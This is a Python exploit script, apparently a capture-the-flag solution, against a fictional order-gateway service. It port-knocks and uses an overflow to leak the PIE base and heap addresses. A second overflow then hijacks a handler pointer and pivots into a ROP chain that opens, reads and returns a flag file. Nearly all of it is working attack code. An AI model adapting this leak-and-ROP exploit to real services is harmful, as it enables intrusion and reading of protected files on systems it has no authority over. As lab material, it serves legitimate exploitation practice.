#!/usr/bin/env python3
"""Black Bazaar order gateway (orderd / BZOG 3.7) -- remote flag read.

knock -> TCP 48173 -> preview-window overflow leaks PIE
      -> certificate overflow rewrites the arena handler pointer
      -> stack pivot into an open/read/write ROP chain (seccomp-allowed syscalls)
"""
import socket, struct, base64, re, sys, time

HOST = "10.99.0.108"
GATE = 48173
SEQ  = [("tcp", 17641), ("udp", 29832), ("tcp", 41907), ("udp", 53124)]
FLAG_PATH = (sys.argv[1] if len(sys.argv) > 1 else "/etc/secret/flag").encode()
FLAGFD    = int(sys.argv[2]) if len(sys.argv) > 2 else 3
CLIENTFD  = int(sys.argv[3]) if len(sys.argv) > 3 else 4

G = dict(pop_rax=0x4775, pop_rdi=0x4779, pop_rsi=0x477d,
         pop_rdx=0x4781, syscall=0x4785, pivot=0x478a)
COMPLETE_REJECT = 0x35a4
p64 = lambda v: struct.pack('<Q', v & (2**64 - 1))

def knock():
    for proto, port in SEQ:
        if proto == "tcp":
            s = socket.socket(); s.setblocking(False)
            try: s.connect_ex((HOST, port))
            except OSError: pass
            time.sleep(0.05); s.close()
        else:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(b"\x00", (HOST, port)); s.close()
        time.sleep(0.15)

def envelope(mode, cert):
    return (b'<order><mode>' + mode + b'</mode><sku>IOS-0DAY-RCE</sku>'
            b'<certificate encoding="base64">' + base64.b64encode(cert) +
            b'</certificate></order>')

class Conn:
    def __init__(self):
        self.s = socket.create_connection((HOST, GATE), 8); self.s.settimeout(8)
        self.banner = self.s.recv(4096)
    def frame(self, x): self.s.sendall(struct.pack('>I', len(x)) + x)
    def recvn(self, n):
        b = b''
        while len(b) < n:
            try: c = self.s.recv(n - len(b))
            except socket.timeout: break
            if not c: break
            b += c
        return b
    def resp(self):
        h = self.recvn(4)
        return self.recvn(struct.unpack('>I', h)[0]) if len(h) == 4 else None

knock()
c = Conn()
print('[*] banner:', c.banner.decode(errors='replace').strip())

# stage 1 -- widen the preview window past the control struct and leak it
c.frame(envelope(b'preview', b'A' * 0x200 + p64(0x300)))
d = base64.b64decode(re.search(rb'base64">([^<]*)</preview', c.resp()).group(1))
reject, stderr_p, arena = struct.unpack('<QQQ', d[0x208:0x220])
pie = reject - COMPLETE_REJECT
print('[+] PIE base   : 0x%x' % pie)
print('[+] &stderr    : 0x%x' % stderr_p)
print('[+] arena base : 0x%x' % arena)
assert pie & 0xfff == 0

g = {k: pie + v for k, v in G.items()}
PATH_AT, BUF_AT = arena + 0x180, arena + 0x300
rop = b''.join([
    p64(g['pop_rax']), p64(2),          p64(g['pop_rdi']), p64(PATH_AT),
    p64(g['pop_rsi']), p64(0),          p64(g['pop_rdx']), p64(0),
    p64(g['syscall']),                                       # open(path,0,0)
    p64(g['pop_rax']), p64(0),          p64(g['pop_rdi']), p64(FLAGFD),
    p64(g['pop_rsi']), p64(BUF_AT),     p64(g['pop_rdx']), p64(0x200),
    p64(g['syscall']),                                       # read(fd,buf,0x200)
    p64(g['pop_rax']), p64(1),          p64(g['pop_rdi']), p64(CLIENTFD),
    p64(g['pop_rsi']), p64(BUF_AT),     p64(g['pop_rdx']), p64(0x200),
    p64(g['syscall']),                                       # write(sock,buf,0x200)
    p64(g['pop_rax']), p64(60),         p64(g['pop_rdi']), p64(0),
    p64(g['syscall']),                                       # exit(0)
])
cert = rop.ljust(0x180, b'\0') + FLAG_PATH.ljust(0x80, b'\0') + p64(0x80) + p64(g['pivot'])
assert len(cert) == 0x210 and len(cert) % 3 == 0

# stage 2 -- same connection, request #2: purchase invokes the hijacked pointer
c.frame(envelope(b'purchase', cert))
out = c.recvn(0x200)
print('[+] %d bytes back:\n%r' % (len(out), out.rstrip(b'\0')))
m = re.search(rb'CSC\{[^{}]+\}', out)
print('\n[FLAG] ' + m.group(0).decode() if m else '\n[-] no CSC{} in output')
